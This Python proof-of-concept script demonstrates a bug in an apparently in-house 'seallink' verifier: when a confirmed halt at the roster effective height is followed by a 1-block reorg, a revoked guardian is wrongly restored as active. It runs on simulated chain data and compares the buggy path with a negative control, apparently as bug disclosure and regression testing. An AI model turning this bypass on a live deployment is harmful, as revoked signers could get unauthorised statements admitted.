"""PoC 6: Depth-1 reorg resurrection of a halted/revoked guardian across a 0x0f retain_active roster transition.

Root cause:
  In verify_origin_and_status (tools/seallink_verifier.py:7854), the 0x0f roster loop invokes
  trace_slot(snum, slot_states[snum], active_roster, max_h=roster_eff_h).
  Inside trace_slot (line 7364), `is_hist_cutoff = (at_height is not None) or (max_h is not None)`
  evaluates to True EVEN during a live tip evaluation (at_height is None).
  Consequently, lines 7698/7719/7744 skip persisting the durable SEAL_SPENT closure on (origin_id, aop)
  when observing the confirmed halt spend at h_halt <= roster_eff_h, and Revision 2 marks the slot
  contested_burned (skipping the final live trace_slot at line 7924).
  A subsequent 1-block reorg dropping tx_halt resurrects the revoked guardian as ACTIVE in Revision 2!
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import copy
from _harness_s2 import (
    GENESIS_MAIN,
    add_confirmed_tx,
    assert_chainview_schema_valid,
    bh,
    build_autonomous_origin_env,
    h32,
    kp,
    sl,
    spend_input_for_policy,
    sv,
)


def _setup_ward_with_active_guardian(with_0x0f: bool):
    tip_h = 748210
    env = build_autonomous_origin_env(
        tag="p6",
        tip_h=tip_h,
        min_h=748000,
        h_origin=748100,
        h_fu=748110,
        h_bind=748120,
        recovery_delay=144,
        with_recovery=True,
        with_ward=True,
        majority_unix=None,  # agent ward (indefinite)
        num_slots=1,
        quorum_min=1,
    )
    cv = env["cv"]
    oid = env["oid"]
    s1 = env["slot_info"][0]

    # Activate Slot 1 via 0x12 at h=748130 -> active_outpoint = (tx_init, 0)
    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(s1["g_seal"]["cpk"], env["k_disp"]["cpk"])}
    act_spk, _ = sl.compile_script_policy(act_pol)
    g1_payload = {
        "type": "seallink-guardian/1", "network": "main", "genesis": GENESIS_MAIN,
        "activation_mode": "initial", "origin_id": oid, "issuer": env["iss_pin"],
        "slot": 1, "revision": 1, "guardian": s1["g_pin"],
        "prev_outpoint": {"txid": s1["vac_tx"], "vout": 0},
        "active_vout": 0, "active_policy": act_pol, "term": {"mode": "indefinite"},
    }
    g1_env = sl.sign_envelope(g1_payload, [env["k_iss_cred"]["sk"]])
    g1_id = sl.object_id(g1_payload)
    g1_assent = sl.sign_envelope({
        "type": "seallink-assent/1", "network": "main", "genesis": GENESIS_MAIN,
        "target_type": "seallink-guardian/1", "target_id": g1_id,
        "nonce": h32("p6-g1-assent-n"),
        "party_id": "g1", "party_role": "guardian", "party_name": s1["g_pin"]["name"],
        "issued_at": cv["block_times"]["748130"] - 60,
        "expires_at": cv["block_times"]["748130"] + 3600,
    }, [s1["g_grant"]["sk"]])
    tx_init = h32("p6-init-0x12")
    cv["txs"][s1["vac_tx"]]["outputs"]["0"]["spent_by_txid"] = tx_init
    add_confirmed_tx(
        cv, tx_init, 748130,
        {"0": {"script_pubkey_hex": act_spk.hex(), "value_sat": 1000}},
        inputs=[spend_input_for_policy(cv, s1["vac_tx"], 0, env["both_pol"])],
        opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g1_env)).hex(),
    )

    ob = copy.deepcopy(env["ob"])
    ob["guardian_records"] = [g1_env]
    ob["guardian_assents"] = [g1_assent]
    ob["initial_guardian_disclosures"] = {"1": {"salt_hex": s1["g_salt"]}}

    rev_num = 1
    if with_0x0f:
        # 0x0f roster transition at h=748200, effective_delay_blocks=10 -> roster_eff_h = 748210 (== tip_h!)
        # Retains Slot 1 (tx_init, 0) via retain_active (same disposer/arbiter keys)
        q1 = {"num": 1, "den": 1, "min": 1}
        ros2_payload = {
            "type": "seallink-guardian-roster/1", "network": "main", "genesis": GENESIS_MAIN,
            "origin_id": oid, "issuer": env["iss_pin"],
            "prev_revision": 1, "revision": 2, "revision_size": 1,
            "disposer_pk": env["k_disp"]["cpk"], "arbiter_pk": env["k_arb"]["cpk"], "challenger_pk": env["k_chal"]["cpk"],
            "prev_roster_outpoint": {"txid": env["ros_tx"], "vout": 0},
            "next_roster_vout": 0, "next_roster_policy": env["both_pol"],
            "effective_delay_blocks": 10,
            "quorums": {"routine_read": q1, "effect_grant": q1, "contract_assent": q1, "custody_change": q1},
            "slots": [{"slot": 1, "action": "retain_active", "active_outpoint": {"txid": tx_init, "vout": 0}, "guardian_id": g1_id}],
        }
        ros2_env = sl.sign_envelope(ros2_payload, [env["k_iss_cred"]["sk"]])
        tx_0f = h32("p6-ros-0x0f")
        cv["txs"][env["ros_tx"]]["outputs"]["0"]["spent_by_txid"] = tx_0f
        add_confirmed_tx(
            cv, tx_0f, 748200,
            {"0": {"script_pubkey_hex": env["both_spk"].hex(), "value_sat": 1000}},
            inputs=[spend_input_for_policy(cv, env["ros_tx"], 0, env["both_pol"])],
            opreturn_hex=sl.encode_opreturn(0x0F, sl.content_addr(ros2_env)).hex(),
        )
        ob["roster_records"] = [ros2_env]
        rev_num = 2

    # Build a valid ward identity-link statement approved by G_bad in rev_num
    k_org = kp("p6-org")
    stmt_payload = {
        "type": "seallink-statement/1", "network": "main", "genesis": GENESIS_MAIN,
        "issuer": {"name": "id/p6-b1", "owner_policy": env["k_b1"]["owner_pol"], "registration": {"txid": env["b1_reg_tx"], "vout": 0}},
        "statement_kind": "identity-link",
        "seq": 1,
        "subject": {
            "relation": "member-of",
            "peer": {"name": "id/p6-org", "owner_policy": k_org["owner_pol"], "registration": {"txid": h32("p6-org-reg"), "vout": 0}},
        },
        "not_before": cv["now"] - 60,
        "not_after": cv["now"] + 3600,
        "guardian_context": {
            "origin_id": oid,
            "ward_name": "id/p6-b1",
            "revision": rev_num,
            "event_class": "contract_assent",
        },
    }
    stmt_env = sl.sign_guardian_envelope(
        stmt_payload,
        [{"slot": 1, "revision": rev_num, "guardian_name": s1["g_pin"]["name"], "signers": [s1["g_grant"]["sk"]]}],
    )

    # Create Step 1 chain (WITH confirmed depth-1 halt spend tx_halt at h=748210)
    cv_halted = copy.deepcopy(cv)
    tx_halt = h32(f"p6-halt-{with_0x0f}")
    cv_halted["txs"][tx_init]["outputs"]["0"]["spent_by_txid"] = tx_halt
    add_confirmed_tx(
        cv_halted, tx_halt, tip_h,
        {"0": {"script_pubkey_hex": env["both_spk"].hex(), "value_sat": 1000}},
        inputs=[spend_input_for_policy(cv_halted, tx_init, 0, act_pol)],
    )
    assert_chainview_schema_valid(cv_halted)

    # Create Step 2 chain (1-block reorg at tip_h=748210' dropping tx_halt -> aop unspent again!)
    cv_reorg = copy.deepcopy(cv)
    assert_chainview_schema_valid(cv_reorg)

    return env, ob, stmt_env, cv_halted, cv_reorg


def main():
    j_scope = ("main", GENESIS_MAIN)

    # --- NEGATIVE CONTROL: Depth-1 halt + 1-block reorg WITHOUT 0x0f -> guardian stays permanently HALTED! ---
    env_n, ob_n, stmt_n, cv_h_n, cv_r_n = _setup_ward_with_active_guardian(with_0x0f=False)
    v_n = env_n["v"]
    j_n = sv.FencedJournal(h32("p6-jn"), chain_scope=j_scope)
    st1_n, err1_n = v_n.verify_origin_and_status(ob_n, sv.ChainView(cv_h_n), journal=j_n)
    assert err1_n is None and st1_n["slots"][1]["state"] == "vacant"
    # Verify durable SEAL_SPENT closure WAS written to journal!
    assert len(j_n.entries) == 1 and j_n.entries[0]["body"]["cause"] == "SEAL_SPENT"
    # After 1-block reorg dropping tx_halt, guardian MUST remain halted and refuse GUARDIAN_INACTIVE!
    st2_n, err2_n = v_n.verify_origin_and_status(ob_n, sv.ChainView(cv_r_n), journal=j_n)
    assert err2_n is None and st2_n["slots"][1]["state"] == "halted"
    ok_n, code_n, _ = v_n.verify_ward_approvals(stmt_n, st2_n, sv.ChainView(cv_r_n), journal=j_n)
    assert (ok_n, code_n) == (False, "GUARDIAN_INACTIVE")
    print(f"[NEGATIVE CONTROL PASS] Without 0x0f: depth-1 halt writes SEAL_SPENT (journal entries={len(j_n.entries)}); after 1-block reorg slot stays '{st2_n['slots'][1]['state']}' -> {code_n}")

    # --- POSITIVE EXPLOIT: Depth-1 halt at h=roster_eff_h + 1-block reorg WITH 0x0f retain_active -> RESURRECTED! ---
    env_e, ob_e, stmt_e, cv_h_e, cv_r_e = _setup_ward_with_active_guardian(with_0x0f=True)
    v_e = env_e["v"]
    j_e = sv.FencedJournal(h32("p6-je"), chain_scope=j_scope)
    # Step 1: Live tip evaluation observes confirmed depth-1 halt spend at h=748210 == roster_eff_h!
    st1_e, err1_e = v_e.verify_origin_and_status(ob_e, sv.ChainView(cv_h_e), journal=j_e)
    assert err1_e is None and st1_e["slots"][1]["state"] == "contested_burned"
    # BUG: ZERO SEAL_SPENT closure was persisted to FencedJournal!
    step1_entries = len(j_e.entries)
    assert step1_entries == 0, f"Expected 0 journal entries due to bug, got {j_e.entries}"
    # Step 2: 1-block reorg drops tx_halt -> REVOKED GUARDIAN IS RESURRECTED AS ACTIVE & ADMITS WARD STATEMENT!
    st2_e, err2_e = v_e.verify_origin_and_status(ob_e, sv.ChainView(cv_r_e), journal=j_e)
    assert err2_e is None and st2_e["slots"][1]["state"] == "active", f"Expected resurrection, got {st2_e}"
    ok_e, code_e, det_e = v_e.verify_ward_approvals(stmt_e, st2_e, sv.ChainView(cv_r_e), journal=j_e)
    assert ok_e is True and code_e is None, f"Expected resurrected guardian ADMIT, got {(ok_e, code_e)}"
    # Also verify full verify_statement entrypoint ADMITS!
    res_stmt = v_e.verify_statement(stmt_e, sv.ChainView(cv_r_e), origin_bundle=ob_e, journal=j_e)
    assert res_stmt.verdict == "ADMIT", f"Expected verify_statement ADMIT, got {res_stmt}"
    print(f"[POSITIVE EXPLOIT CONFIRMED] With 0x0f retain_active: depth-1 halt at roster_eff_h writes {step1_entries} journal closures; after 1-block reorg revoked guardian RESURRECTS as '{st2_e['slots'][1]['state']}' and verify_statement ADMITS (rev={det_e['verified_revision']})!")
    print("ALL POC_06 ASSERTIONS PASSED")


if __name__ == "__main__":
    main()
